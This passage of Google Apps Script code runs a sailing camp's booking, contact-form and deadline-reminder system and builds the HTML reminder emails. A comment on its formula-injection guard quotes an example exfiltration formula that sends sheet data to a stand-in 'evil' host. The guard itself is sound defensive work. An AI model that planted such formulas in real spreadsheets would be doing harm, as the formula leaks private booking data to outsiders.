  const b = { booking_id: 'TEST', sailor_id: 'TEST', sailor_name: 'Test Sailor', camp_id: camp.camp_id, camp_title: camp.title,
    amount: Number(camp.price || 0) + t.fee, late_fee_applied: t.fee ? 'Y' : 'N', reference: `BTS ${camp.ref_code} TEST`.slice(0, 18),
    payment_due: t.due, status: 'Awaiting payment' };
  sendBookingEmails_({ camp, parent: { name: 'James Foster', email: me }, sailors: [sailor], created: [b] }, s, me);
}

/* Send yourself a test email using the current Settings, to check sender name and reply-to. */
function testEmail() {
  const s = settings_();
  sendMail_(Session.getEffectiveUser().getEmail(), 'BTS booking test email', emailWrap_('<p>If you can read this, emails work.</p>', s), s);
}

function seedSettings_() {
  const have = new Set(rows_('Settings').map(r => r.key));
  [
    ['sender_name', 'Beyond the Shift', 'Name shown as the sender'],
    ['reply_to', '', 'A beyondtheshift.co.uk address, so replies land in the normal inbox'],
    ['notify_emails', '', 'Who gets a copy of each booking (comma-separated), e.g. James and Kai'],
    ['master_emails', '', 'Coach accounts: these sign-in emails see EVERY family on My bookings (comma-separated). Blank = nobody'],
    ['bank_account_name', '', 'Shown ONLY to signed-in parents and in booking emails'],
    ['bank_sort_code', '', 'e.g. 12-34-56'],
    ['bank_account_number', '', '8 digits'],
    ['payment_note', 'Payment is due 7 days after booking, or 7 days before the camp if that is sooner. Bookings made in the final 7 days include a £20 late booking fee.', 'Extra line under the bank details'],
    ['medical_form_url', 'https://docs.google.com/forms/d/e/1FAIpQLScmOkxPW_HbmuHhicCGmGYDoMkjkoaw5JGdzGMCqr2qwxXnjg/viewform', 'The medical & image release Google Form'],
    ['medical_form_id', '', 'The medical form\'s editor URL (.../forms/d/<id>/edit) or id. setup() then watches the form directly'],
    ['medical_form_id_2', '', 'The second medical form (Medical and Image Release Form #2): its editor URL. Then run setupMedical'],
    ['camp_email', '', 'Who gets the sailor list and medical notes 7 days and 1 day before each camp. Blank = master_emails'],
    ['medical_prefill_url', '', 'Optional override. Blank = the form link with the sailor\'s full name filled in'],
    ['medical_tab', 'Medical responses', 'Name of the tab the medical form writes to. After linking the form, rename its new "Form responses" tab to this'],
    ['medical_q_email', 'Email address', 'Only used if the form collects email addresses'],
    ['medical_q_sailor', 'Sailors full name', 'Exact question title in the form for the sailor name'],
    ['season_start', '2026-09-01', 'Medical forms dated before this are treated as last season (needs redoing)'],
    ['site_url', 'https://beyondtheshift.co.uk/', 'Base URL of the site, ending in /'],
    ['fallback_form_url', 'https://forms.gle/X7offBwNaL24wZ4t7', 'Old Google booking form, linked from the beta banner'],
  ].forEach(([k, v, n]) => { if (!have.has(k)) append_('Settings', { key: k, value: v, notes: n }); });
}

/* Upcoming BTS camps from beta/data/events.js. Payment due dates are worked out per booking (see PAY_DAYS). Capacity blank = unlimited. */
function seedCamps_() {
  const have = new Set(rows_('Camps').map(r => r.camp_id));
  const d = s => new Date(s + 'T12:00:00');
  [
    ['winterChristmas', 'Christmas Camp', '2026-12-19', '2026-12-23', 'Poole Yacht Club', 450, 'XMAS26', '2026-11-28'],
    ['winterNY1', 'New Year’s Camp #1', '2026-12-27', '2026-12-30', 'Poole Yacht Club', 360, 'NY1-26', '2026-12-06'],
    ['winter9', 'Winter Series #9', '2027-02-13', '2027-02-14', 'Poole Yacht Club', 180, 'WTS9-27', '2027-01-23'],
    ['winterFebruary', 'February Training Camp', '2027-02-15', '2027-02-19', 'Poole Yacht Club', 450, 'FEB27', '2027-01-25'],
    ['winter10', 'Winter Series #10', '2027-02-20', '2027-02-21', 'Poole Yacht Club', 180, 'WTS10-27', '2027-01-30'],
  ].forEach(([id, title, start, end, venue, price, ref, deadline]) => {
    if (have.has(id)) return;
    append_('Camps', { camp_id: id, title, start: d(start), end: d(end), venue, price, ref_code: ref,
      booking_deadline: d(deadline), late_fee: 20, capacity: '', open: 'N' });
  });
}

/* ---------------- Sheet helpers ---------------- */

/* Works both ways: opened from the sheet (Extensions ▸ Apps Script), or as a standalone project,
 * where setup() creates the "BTS Bookings" sheet and remembers its id in Script Properties. */
let SS_;
function ss_() {
  if (SS_) return SS_;
  if (BOOKINGS_SHEET_ID) return (SS_ = SpreadsheetApp.openById(BOOKINGS_SHEET_ID));
  SS_ = SpreadsheetApp.getActiveSpreadsheet();
  if (!SS_) {
    const id = PropertiesService.getScriptProperties().getProperty('SHEET_ID');
    if (!id) throw new Error('No bookings sheet yet. Run setup first.');
    SS_ = SpreadsheetApp.openById(id);
  }
  return SS_;
}
function sh_(name) { return ss_().getSheetByName(SHEET_NAMES[name] || name); }
function headers_(name) { return sh_(name).getRange(1, 1, 1, sh_(name).getLastColumn()).getValues()[0]; }

function rows_(name) {
  const sh = sh_(name);
  if (sh.getLastRow() < 2) return [];
  const v = sh.getRange(1, 1, sh.getLastRow(), sh.getLastColumn()).getValues();
  const h = v.shift();
  return v.map((r, i) => { const o = { _row: i + 2 }; h.forEach((k, j) => { o[k] = typeof r[j] === 'string' ? unsafeCell_(r[j].trim()) : r[j]; }); return o; })
    .filter(o => h.some(k => o[k] !== ''));
}
function append_(name, obj) { sh_(name).appendRow(headers_(name).map(k => (obj[k] === undefined ? '' : safeCell_(obj[k])))); }
function update_(name, row, obj) {
  const h = headers_(name);
  Object.keys(obj).forEach(k => { const c = h.indexOf(k); if (c > -1) sh_(name).getRange(row, c + 1).setValue(safeCell_(obj[k])); });
}
/* Formula-injection guard (security review 17 Nov 2026). Every value the script writes goes through here, so text
 * a parent typed can never run as a formula (e.g. =IMAGE("https://evil/?"&A1) leaking the sheet) when James or Kai
 * open it. A leading apostrophe makes Sheets keep the value as plain text. Phone numbers like "+44 7700 900123"
 * contain no letters or brackets, so they are left alone. */
const RISKY_CELL = /^[=@\t\r]|^[+-].*[^0-9\s().+-]/;
function safeCell_(v) { return typeof v === 'string' && RISKY_CELL.test(v) ? "'" + v : v; }
/* If Sheets kept the apostrophe as part of the text, drop it again when reading. */
function unsafeCell_(v) { return v.charAt(0) === "'" && RISKY_CELL.test(v.slice(1)) ? v.slice(1) : v; }
function deleteRow_(name, row) { sh_(name).deleteRow(row); }
function colRange_(name, key) {
  const sh = sh_(name); const c = headers_(name).indexOf(key) + 1;
  if (!c) throw new Error(`Column ${key} missing on ${name}`);
  return sh.getRange(2, c, sh.getMaxRows() - 1, 1);
}
function textCols_(name, keys) { keys.forEach(k => colRange_(name, k).setNumberFormat('@')); }
function dateCols_(name, keys) { keys.forEach(k => colRange_(name, k).setNumberFormat('ddd d mmm yyyy')); }
function dateTimeCols_(name, keys) { keys.forEach(k => colRange_(name, k).setNumberFormat('d mmm yyyy hh:mm')); }
function dropdown_(name, key, list) {
  colRange_(name, key).setDataValidation(SpreadsheetApp.newDataValidation().requireValueInList(list, true).setAllowInvalid(false).build());
}

function withLock_(fn) {
  const lock = LockService.getScriptLock();
  if (!lock.tryLock(20000)) fail_('We are busy right now. Please try again in a moment.');
  try { const r = fn(); SpreadsheetApp.flush(); return r; } finally { lock.releaseLock(); }
}

/* ---------------- Website questions (contact forms) ----------------
 * 4 Dec 2026 (Kai): the forms on the site email us instead of opening WhatsApp, and we answer by email.
 * Each question is saved in "Website contacts" with WHERE it was sent from (page, section, the page before),
 * so a question from the Volos coaching page can be handled differently from one on a general guide.
 * No email goes to the address typed in (that would let anyone use us to send mail); James and Kai get a copy
 * with Reply-To set to the sender, so pressing Reply answers them. */
const CONTACT_PER_EMAIL = 4;   // per hour, per address
const CONTACT_PER_HOUR = 60;   // per hour, everyone together
function contact_(req) {
  if (req.website) return { sent: true };   // honeypot field filled in: a bot. Pretend it worked.
  const name = text_(req.name, 80, 'your name');
  const email = cleanEmail_(req.email);
  const wantsCall = req.call === true;
  const phone = text_(req.phone, 30, wantsCall ? 'your phone number' : '');
  const message = text_(req.message, 3000);
  const cache = CacheService.getScriptCache();
  const kE = 'contact:' + email, kAll = 'contact:all';
  const nE = Number(cache.get(kE) || 0), nAll = Number(cache.get(kAll) || 0);
  if (nE >= CONTACT_PER_EMAIL || nAll >= CONTACT_PER_HOUR || MailApp.getRemainingDailyQuota() <= MAIL_RESERVE)
    fail_('We have had a lot of messages in the last hour. Please message James on WhatsApp instead.', 'BUSY');
  cache.put(kE, String(nE + 1), 3600); cache.put(kAll, String(nAll + 1), 3600);
  const row = {
    created: new Date(), name, email, phone, wants_call: wantsCall ? 'Y' : '',
    topic: text_(req.topic, 80), interests: text_(req.interests, 200), message,
    source: text_(req.source, 120), page: text_(req.page, 200), section: text_(req.section, 80), came_from: text_(req.came_from, 300),
    status: 'New', notes: '',
  };
  if (!sh_('Contacts')) setup();   // first question after this update: add the tab
  append_('Contacts', row);
  const s = settings_();
  const where = row.source || row.page || 'the website';
  const line = (k, v) => v ? `<tr><td style="padding:3px 12px 3px 0;color:#667"><b>${k}</b></td><td style="padding:3px 0">${esc_(v)}</td></tr>` : '';
  notifyAdmins_(s, `Website question from ${name} (${where})${wantsCall ? ': wants a call' : ''}`,
    `<p><strong>${esc_(name)}</strong> sent a question from <strong>${esc_(where)}</strong>. Press Reply to answer them by email.</p>
     <table style="border-collapse:collapse;font-size:14px">${line('Email', email)}${line('Wants a call', wantsCall ? 'Yes: ' + phone : '')}${line('Phone', wantsCall ? '' : phone)}${line('About', row.topic)}${line('Interested in', row.interests)}${line('Page', row.page)}${line('Section', row.section)}${line('Came from', row.came_from)}</table>
     <p style="white-space:pre-wrap;padding:12px 14px;background:#f3f6fa;border-radius:8px">${esc_(message || '(no message)')}</p>`, email);
  return { sent: true };
}

/* ---------------- Deadline reminders (email lists) ----------------
 * 14 Dec 2026 (James): "Remind me" on the season calendar puts an email address on a list, and we email it at
 * 9am (UK time) the day before each deadline on that list. Lists (same keys as calendar/remind-lists.js):
 *   ev:<event id>  every deadline row in data/events.js whose `of` is that event
 *   rig:4|6|7      every deadline for that rig
 * The deadlines are read from the LIVE site's data/events.js each time, so a date fixed on the site (or by the daily
 * source check) is what goes out. Everyone gets a "you're on the list" email straight away with a link to
 * /reminders/?t=<token>, where they can change lists or stop; every reminder carries the same link.
 * Only reminders go to these addresses, unless news = Y: they ticked the separate, optional camp news box. */
const REMIND_PER_EMAIL = 6;    // sign-ups per hour, per address
const REMIND_PER_HOUR = 120;   // sign-ups per hour, everyone together
const REMIND_LIST = /^(ev:[a-z0-9-]{1,40}|rig:[467])$/;
const SITE = 'https://beyondtheshift.co.uk';

function remindLists_(v) {
  const list = (Array.isArray(v) ? v : String(v || '').split(',')).map(k => String(k).trim()).filter(k => REMIND_LIST.test(k));
  return Array.from(new Set(list)).slice(0, 40);
}
function remindRow_(by, value) {
  if (!sh_('Reminders')) setup();   // first sign-up after this update: add the tab and the 9am trigger
  return rows_('Reminders').find(r => String(r[by]) === String(value)) || null;
}

function remindJoin_(req) {
  if (req.website) return { joined: true };   // honeypot filled in: a bot. Pretend it worked.
  const email = cleanEmail_(req.email);
  const lists = remindLists_(req.lists), news = req.news === true;
  if (!lists.length) fail_('Pick at least one list of deadlines.');
  const cache = CacheService.getScriptCache();
  const kE = 'remind:' + email, kAll = 'remind:all';
  const nE = Number(cache.get(kE) || 0), nAll = Number(cache.get(kAll) || 0);
  if (nE >= REMIND_PER_EMAIL || nAll >= REMIND_PER_HOUR || MailApp.getRemainingDailyQuota() <= MAIL_RESERVE)
    fail_('Lots of sign-ups in the last hour. Please try again later.', 'BUSY');
  cache.put(kE, String(nE + 1), 3600); cache.put(kAll, String(nAll + 1), 3600);
  const res = withLock_(() => {
    const now = new Date(), row = remindRow_('email', email);
    if (row) {
      const was = row.status === 'Active' ? remindLists_(row.lists) : [];
      const merged = remindLists_(was.concat(lists));
      const newsNow = news && !yes_(row.news);
      update_('Reminders', row._row, Object.assign({ lists: merged.join(','), status: 'Active', updated: now }, newsNow ? { news: 'Y', news_at: now } : {}));
      return { token: row.token, lists: merged, added: merged.filter(k => was.indexOf(k) < 0), fresh: !was.length, news: newsNow };
    }
    const token = Utilities.getUuid().replace(/-/g, '') + shortId_();
    append_('Reminders', { email, lists: lists.join(','), token, status: 'Active', created: now, updated: now, last_sent: '', sent_count: 0, page: text_(req.page, 200), news: news ? 'Y' : '', news_at: news ? now : '' });
    return { token, lists, added: lists, fresh: true, news };
  });
  // "You're on the list": on a first sign-up (or coming back), and when lists are added, so the address owner always knows
  if (res.added.length || res.news) {
    try { remindWelcome_(email, res, settings_()); } catch (err) { console.error('Reminder welcome email failed: ' + err); }
  }
  /* The manage token goes back only on a fresh sign-up (nobody active on this address), so the browser that signed up
   * can untick lists in the calendar. Typing someone else's active address never hands over control of their lists. */
  return res.fresh ? { joined: true, t: res.token } : { joined: true };
}
function remindGet_(t) {
  const row = remindRow_('token', String(t || '').slice(0, 80));
  if (!t || !row) fail_("That link isn't right or has expired. You can sign up again from the calendar.", 'NOTFOUND');
  return { email: row.email, lists: row.status === 'Active' ? remindLists_(row.lists) : [], news: yes_(row.news) };
}
function remindSave_(t, lists, news) {   // news left out = unchanged
  return withLock_(() => {
    const row = remindRow_('token', String(t || '').slice(0, 80));
    if (!t || !row) fail_("That link isn't right or has expired.", 'NOTFOUND');
    const keep = remindLists_(lists);
    const change = { lists: keep.join(','), status: keep.length ? 'Active' : 'Unsubscribed', updated: new Date() };
    if (typeof news === 'boolean' && news !== yes_(row.news)) { change.news = news ? 'Y' : ''; change.news_at = news ? new Date() : ''; }
    update_('Reminders', row._row, change);
    return { email: row.email, lists: keep, news: 'news' in change ? change.news === 'Y' : yes_(row.news) };
  });
}

/* The deadlines on the live site. Each event in data/events.js sits on one line; read the fields we need from it. */
function remindData_(fresh) {
  const cache = CacheService.getScriptCache();
  if (!fresh) { const c = cache.get('remind:data'); if (c) return JSON.parse(c); }
  const url = (settings_().events_url || SITE + '/data/events.js') + '?t=' + Date.now();
  const txt = UrlFetchApp.fetch(url, { muteHttpExceptions: true, followRedirects: true }).getContentText();
  const str = (l, k) => { const m = l.match(new RegExp('\\b' + k + ':\\s*"((?:[^"\\\\]|\\\\.)*)"')); return m ? m[1].replace(/\\"/g, '"') : ''; };
  const events = {}, deadlines = [];
  txt.split('\n').forEach(l => {
    const id = str(l, 'id');
    if (!id || !/\bstart:/.test(l)) return;
    const rigs = ((l.match(/\brigs:\s*\[([^\]]*)\]/) || [])[1] || '').split(',').map(Number).filter(Boolean);
    const e = { id, name: str(l, 'name'), start: str(l, 'start'), end: str(l, 'end'), venue: str(l, 'venue'), url: str(l, 'url'), type: str(l, 'type'), of: str(l, 'of'), note: str(l, 'note'), rigs };
    events[id] = e;
    if (e.type === 'deadline' && /^\d{4}-\d\d-\d\d$/.test(e.start)) deadlines.push(e);
  });
  if (!deadlines.length) throw new Error('No deadlines found in ' + url);
  deadlines.sort((a, b) => a.start < b.start ? -1 : 1);
  const data = { events, deadlines };
  cache.put('remind:data', JSON.stringify(data), 3 * 3600);
  return data;
}
function remindItems_(lists, data) {
  return data.deadlines.filter(d => lists.some(k => {
    const [kind, v] = k.split(':');
    return kind === 'ev' ? d.of === v : kind === 'rig' ? d.rigs.indexOf(Number(v)) >= 0 : false;
  }));
}
function remindLabel_(k, data) {
  const [kind, v] = k.split(':');
  if (kind === 'rig') return 'All ILCA ' + v + ' deadlines';
  return data.events[v] ? data.events[v].name.replace(/^ILCA (?=Senior|U21)/, '') : v;
}
const remindDay_ = iso => Utilities.formatDate(new Date(iso + 'T12:00:00Z'), TZ, 'EEE d MMM yyyy');
const remindToday_ = (plus) => Utilities.formatDate(new Date(Date.now() + (plus || 0) * 864e5), TZ, 'yyyy-MM-dd');

/* ---------- How the reminder emails look (25 Dec 2026, James: same theme as the camps page) ----------
 * Photo hero with a two-line title, stats strip, "next camp" card with a date badge, numbered route, guide cards.
 * Tables + inline styles, because email apps ignore most CSS; the <style> part only adds the fonts and the phone layout.
 * If the camps can't be read, that part is left out and the reminder still goes. Pictures live at /img/email/. */
const M_FONT = "Montserrat,'Segoe UI',Helvetica,Arial,sans-serif";
const M_HEAD = "'Barlow Condensed','Arial Narrow','Roboto Condensed',Helvetica,Arial,sans-serif";
const M_PHOTOS = ['cliffs', 'fleet', 'fleet-dec', 'hike-dec', 'plane', 'reach', 'reach-dec', 'santa', 'smile', 'spray', 'spray-dec', 'upwind', 'volos'];
const M_CC = '<a href="https://creativecommons.org/licenses/by-sa/3.0/" style="color:#8193b2">CC BY-SA 3.0</a>';
/* Camps that aren't in the site's data/camps.js (Volos has a page built by hand). credit = shown under the camps. */
const M_CAMPS = {
  'volos-support': { slug: 'volos-worlds-2027', photo: 'volos', title: 'ILCA 6 Youth Worlds, Volos', intro: '5 days of pre-training, a rest day and 6 days of race support.', credit: `<a href="https://commons.wikimedia.org/wiki/File:Volos_view_from_Pelion.JPG" style="color:#8193b2">Tsints</a>, ${M_CC}, cropped` },
};
/* Published guides only. Photos: /img/email/guide-<key>.jpg */
const M_GUIDES = {
  volos: { url: '/advice/volos-guide/', gold: 'Start here', k: 'Kai\'s Guide to Volos', title: 'Everything for the trip', text: 'Entry, travel, accommodation, charter boats and coaching for the 2027 Youth Worlds.', go: 'Open the guide', credit: `<a href="https://commons.wikimedia.org/wiki/File:Volos_Promenade_City@20171022.JPG" style="color:#8193b2">Hajotthu</a>, ${M_CC}` },
  road: { url: '/advice/road-to-volos/', k: 'The road to Volos', title: 'Why each venue', text: 'How the summer camps fit together on the way to the Worlds.', go: 'Read the plan', credit: `<a href="https://commons.wikimedia.org/wiki/File:Volos_view_from_Pelion.JPG" style="color:#8193b2">Tsints</a>, ${M_CC}` },
  start: { url: '/advice/new-to-ilca/', k: 'Kai\'s guide', title: 'New to ILCAs', text: 'Which rig, buying a boat, boatwork, towing, and UK training and racing.', go: 'Open the guide', credit: 'James Foster' },
  weymouth: { url: '/venues/weymouth/', k: 'Venue guide', title: 'Weymouth & Portland', text: 'Which side pays in each breeze, tide, launching, and a guide for parents.', go: 'Open the guide', credit: 'Portland Port' },
};
const mDate_ = (iso, f) => Utilities.formatDate(new Date(iso + 'T12:00:00Z'), TZ, f);
/* "13–14 Feb", or "29 May – 6 Jun" */
const mSpan_ = (a, b) => !b || a === b ? mDate_(a, 'd MMM') : mDate_(a, 'MMM') === mDate_(b, 'MMM') ? `${mDate_(a, 'd')}–${mDate_(b, 'd MMM')}` : `${mDate_(a, 'd MMM')} – ${mDate_(b, 'd MMM')}`;
const mGap_ = (a, b) => Math.round((new Date(b + 'T12:00:00Z') - new Date(a + 'T12:00:00Z')) / 864e5);

const M_CAPS = `letter-spacing:1.6px;text-transform:uppercase;font:800 11px/1.5 ${M_FONT}`;
const mHead_ = (size, colour) => `font:800 ${size}px/1 ${M_HEAD};text-transform:uppercase;color:${colour || '#ffffff'}`;
const M_TABLE = 'role="presentation" cellpadding="0" cellspacing="0" border="0"';

function mBtn_(url, label, kind) {
  const [bg, line, tx] = kind === 'line' ? ['#0c1d3d', '#4a6696', '#ffffff'] : kind === 'wa' ? ['#25d366', '#25d366', '#052a13'] : ['#2463eb', '#2463eb', '#ffffff'];
  return `<table ${M_TABLE} style="display:inline-table;margin:0 10px 10px 0"><tr><td bgcolor="${bg}" style="border-radius:8px;border:1px solid ${line}"><a href="${esc_(url)}" style="display:inline-block;padding:15px 20px;font:700 13px/1 ${M_FONT};letter-spacing:.8px;text-transform:uppercase;color:${tx};text-decoration:none">${esc_(label)}</a></td></tr></table>`;
}
function mTitle_(small, big, text) {
  return `<p style="margin:0 0 8px;${M_CAPS};color:#8fb5ff">${esc_(small)}</p><h2 class="h2" style="margin:0 0 ${text ? 10 : 18}px;${mHead_(38)}">${esc_(big)}</h2>${text ? `<p style="margin:0 0 20px;font:500 15px/1.6 ${M_FONT};color:#a3b3cb">${esc_(text)}</p>` : ''}`;
}
function mGo_(label, colour) { return `<p style="margin:10px 0 0;${M_CAPS};color:${colour || '#8fb5ff'}">${esc_(label)} &rarr;</p>`; }
function mBg_(file, extra) { const u = `${SITE}/img/email/${file}`; return `background="${u}" style="background:#0c1d3d url('${u}') center/cover no-repeat;${extra || ''}"`; }

/* The strip under the title: [small label, big value, small line] */
function mHud_(cells) {
  return `<table ${M_TABLE} width="100%" bgcolor="#061a3a" style="border-radius:12px;border:1px solid #2b4778;border-collapse:separate"><tr>${cells.map((c, i) =>
    `<td class="hud" width="${Math.floor(100 / cells.length)}%" valign="top" style="padding:14px 16px 15px;${i ? 'border-left:1px solid #21396a' : ''}"><p style="margin:0;${M_CAPS};font-size:10px;color:#8fb5ff">${esc_(c[0])}</p>
      <p class="hudn" style="margin:5px 0 3px;${mHead_(26, i ? '#ffffff' : '#ffd27a')}">${esc_(c[1])}</p><p style="margin:0;font:700 11px/1.4 ${M_FONT};color:#b9c8e2">${esc_(c[2])}</p></td>`).join('')}</tr></table>`;
}
/* Dates still to come: one card, one row each */
function mDates_(items, more) {
  return `<table ${M_TABLE} width="100%" bgcolor="#0c1d3d" style="border-radius:12px;border:1px solid #233a66;border-collapse:separate">${items.map((d, i) =>
    `<tr><td width="64" align="center" valign="middle" style="padding:12px 0 12px 8px;${i ? 'border-top:1px solid #1d3259' : ''}"><span style="${mHead_(28)}">${mDate_(d.start, 'd')}</span><br><span style="${M_CAPS};color:#8fb5ff">${mDate_(d.start, 'MMM')}</span></td>
      <td valign="middle" style="padding:12px 16px 12px 10px;${i ? 'border-top:1px solid #1d3259' : ''}"><a href="${SITE}/calendar/#event=${encodeURIComponent(d.id)}" style="font:700 15px/1.4 ${M_FONT};color:#e6edf7;text-decoration:none">${esc_(d.name)}</a></td></tr>`).join('')}
    ${more > 0 ? `<tr><td colspan="2" style="padding:12px 18px 14px;border-top:1px solid #1d3259;font:600 13px/1.4 ${M_FONT};color:#a3b3cb">And ${more} more after that</td></tr>` : ''}</table>`;
}

/* The next three camps with places, as on the camps page. Returns '' if there are none or something can't be read. */
function mCamps_() {
  try {
    const today = remindToday_(), camps = publicCamps_().filter(c => !c.full && c.start > today).slice(0, 3);
    if (!camps.length) return '';
    const pages = mCampPages_(), used = [];
    const photo = want => {   // the camp's own photo, or another of ours if a camp above already shows it
      const pick = [want, 'fleet', 'plane', 'cliffs', 'reach'].filter(x => M_PHOTOS.indexOf(x) >= 0 && used.indexOf(x) < 0)[0];
      used.push(pick); return pick;
    };
    const list = camps.map(c => {
      const p = M_CAMPS[c.camp_id] || pages[c.camp_id] || {}, days = mGap_(c.start, c.end) + 1;
      return { c, title: p.title || c.title, credit: p.credit || '', text: p.intro || '', url: SITE + (p.slug ? `/camps/${p.slug}/` : `/book/?camp=${encodeURIComponent(c.camp_id)}`), book: `${SITE}/book/?camp=${encodeURIComponent(c.camp_id)}`,
        pic: `camp-${photo(p.photo)}.jpg`, when: mSpan_(c.start, c.end), meta: `${days} ${days === 1 ? 'day' : 'days'} · ${c.venue}`,
        left: `<span style="color:${c.places_left <= 2 ? '#ffd27a' : '#6ee7b7'}">${esc_(c.places_label)}</span>` };
    });
    const f = list[0], gap = mGap_(today, f.c.start);
    const first = `<table ${M_TABLE} width="100%" bgcolor="#0c1d3d" style="border-radius:14px;border:1px solid #233a66;border-collapse:separate">
      <tr><td class="feat" height="260" valign="bottom" ${mBg_(f.pic, 'height:260px;border-radius:13px 13px 0 0;padding:16px')}>
        <a href="${esc_(f.url)}" style="text-decoration:none"><table ${M_TABLE}><tr><td align="center" bgcolor="#061a3a" style="padding:10px 15px 9px;border-radius:9px;border:1px solid #35517f"><span style="${mHead_(32)}">${esc_(f.when.replace(/ [A-Z][a-z]+$/, ''))}</span><br><span style="${M_CAPS};color:#8fb5ff">${mDate_(f.c.end, 'MMM')}</span></td></tr></table></a></td></tr>
      <tr><td class="pad" style="padding:22px 24px 16px"><table ${M_TABLE}><tr><td bgcolor="#1b3563" style="padding:7px 14px;border-radius:99px;${M_CAPS};color:#a9cbff"><span style="color:#5b93ff">&#9679;</span>&nbsp; Next camp · ${gap === 1 ? 'starts tomorrow' : `starts in ${gap} days`}</td></tr></table>
        <h3 class="h2" style="margin:14px 0 9px;${mHead_(38)}"><a href="${esc_(f.url)}" style="color:#ffffff;text-decoration:none">${esc_(f.title)}</a></h3>
        <p style="margin:0 0 10px;font:700 14px/1.5 ${M_FONT};color:#a3b3cb">${esc_(f.meta)} · ${f.left}</p>
        ${f.text ? `<p style="margin:0 0 18px;font:500 15px/1.6 ${M_FONT};color:#e6edf7">${esc_(f.text)}</p>` : ''}
        ${mBtn_(f.book, 'Book this camp')}${mBtn_(f.url, 'See the camp', 'line')}</td></tr></table>`;
    const stops = list.slice(1).map((x, i) => `<tr><td class="pin" width="60" align="left" valign="middle" style="background:linear-gradient(#2463eb,#2463eb) 20px 0/4px 100% no-repeat">
        <table ${M_TABLE}><tr><td width="42" height="42" align="center" valign="middle" bgcolor="#2463eb" style="border-radius:50%;border:2px solid #ffffff;${mHead_(20)}">${i + 2}</td></tr></table></td>
      <td style="padding:16px 0 0"><table ${M_TABLE} width="100%" bgcolor="#0c1d3d" style="border-radius:14px;border:1px solid #233a66;border-collapse:separate"><tr>
        <td class="stk pic" width="32%" ${mBg_(x.pic, 'border-radius:13px 0 0 13px')}><a href="${esc_(x.url)}" style="display:block;height:150px;text-decoration:none">&nbsp;</a></td>
        <td class="stk" valign="middle" style="padding:16px 18px 18px"><a href="${esc_(x.url)}" style="text-decoration:none"><p style="margin:0 0 5px;${M_CAPS};color:#8fb5ff">${esc_(x.when)}</p>
          <p style="margin:0 0 7px;${mHead_(28)}">${esc_(x.title)}</p><p style="margin:0;font:700 13px/1.5 ${M_FONT};color:#a3b3cb">${esc_(x.meta)}<br>${x.left}</p>${mGo_('See the camp')}</a></td></tr></table></td></tr>`).join('');
    return mTitle_('Train with us', 'Our next camps', 'Coached training for ILCA 4 and 6 sailors.') + first
      + (stops ? `<table ${M_TABLE} width="100%">${stops}</table>` : '') + `<div style="padding-top:20px">${mBtn_(SITE + '/camps/', 'See every camp', 'line')}</div>`
      + list.filter(x => x.credit).map(x => `<p style="margin:6px 0 0;font:500 10px/1.5 ${M_FONT};color:#8193b2">Volos photo: ${x.credit}</p>`).join('');
  } catch (err) { console.error('Reminder email: camps left out. ' + err); return ''; }
}
/* Page address, photo and one-line description of each camp, from the live site's data/camps.js (one camp starts on each line). */
function mCampPages_() {
  const cache = CacheService.getScriptCache(), hit = cache.get('remind:camps');
  if (hit) return JSON.parse(hit);
  const out = {};
  try {
    UrlFetchApp.fetch(SITE + '/data/camps.js?t=' + Date.now(), { muteHttpExceptions: true }).getContentText().split('\n').forEach(l => {
      const id = l.match(/^\s*"([\w-]+)":\s*\{/), get = k => (l.match(new RegExp('"' + k + '":\\s*"([a-z0-9-]+)"')) || [])[1] || '';
      if (id) out[id[1]] = { slug: get('slug'), photo: get('photo'), intro: (l.match(/"intro":\s*"([^"\\]*)"/) || [])[1] || '' };
    });
    cache.put('remind:camps', JSON.stringify(out), 3 * 3600);
  } catch (err) { console.error('Reminder email: camp pages not read. ' + err); }
  return out;
}
function mGuides_(items) {
  const has = r => items.some(d => d.rigs.indexOf(r) >= 0);
  const g = items.some(d => d.of === 'i6-youth-worlds') ? ['volos', 'road'] : has(4) || has(6) ? ['start', 'weymouth'] : ['weymouth', 'volos'];
  return mTitle_('Free to read', 'From our guides') + `<table ${M_TABLE} width="100%"><tr>${g.map((k, i) => {
    const x = M_GUIDES[k], url = SITE + x.url, c = x.gold ? '#ffd27a' : '#8fb5ff';
    return `<td class="stk gd" width="50%" valign="top" style="padding:0 ${i ? '0 0 8px' : '8px 0 0'}"><table ${M_TABLE} width="100%" bgcolor="${x.gold ? '#1f2a3f' : '#0b2a59'}" style="border-radius:16px;border:${x.gold ? '2px solid #ffd27a' : '1px solid #34508a'};border-collapse:separate${x.gold ? ';box-shadow:0 0 22px rgba(255,190,80,.35)' : ''}">
      <tr><td height="130" valign="top" ${mBg_(`guide-${k}.jpg`, 'height:130px;border-radius:14px 14px 0 0;padding:0')}><a href="${url}" style="display:block;height:118px;padding:12px 0 0 12px;text-decoration:none">${x.gold ? `<span style="display:inline-block;padding:4px 11px;border-radius:99px;background:#ffd27a;${M_CAPS};font-size:10px;color:#3a2600">${esc_(x.gold)}</span>` : '&nbsp;'}</a></td></tr>
      <tr><td style="padding:16px 18px 18px"><a href="${url}" style="text-decoration:none"><p style="margin:0 0 6px;${M_CAPS};font-size:10px;color:${c}">${esc_(x.k)}</p><p style="margin:0 0 7px;${mHead_(27)}">${esc_(x.title)}</p>
        <p style="margin:0;font:500 14px/1.55 ${M_FONT};color:#b9c8e2">${esc_(x.text)}</p>${mGo_(x.go, c)}</a></td></tr></table></td>`;
  }).join('')}</tr></table><p style="margin:12px 0 0;font:500 10px/1.5 ${M_FONT};color:#8193b2">Photos: ${g.map(k => M_GUIDES[k].credit).join(' · ')}</p>`;
}

/* o: { tag, small, big, intro (html), hud, buttons (html), main (html), items (their coming dates, to choose camps and guides), token, preview } */
function mPage_(o) {
  const manage = SITE + '/reminders/?t=' + encodeURIComponent(o.token);
  const camps = o.items.some(d => d.rigs.indexOf(4) >= 0 || d.rigs.indexOf(6) >= 0) ? mCamps_() : '';   // our camps are for ILCA 4 and 6
  const row = (inner, extra) => `<tr><td class="pad" style="padding:44px 28px 0" ${extra || ''}>${inner}</td></tr>`;
  const hero = `${SITE}/img/email/hero.jpg`, grid = `${SITE}/img/email/grid.png`;
  return `<!doctype html><html lang="en-GB"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><meta name="color-scheme" content="dark"><meta name="supported-color-schemes" content="dark">
<style>@import url('https://fonts.googleapis.com/css2?family=Barlow+Condensed:wght@800&family=Montserrat:wght@500;600;700;800&display=swap');</style>
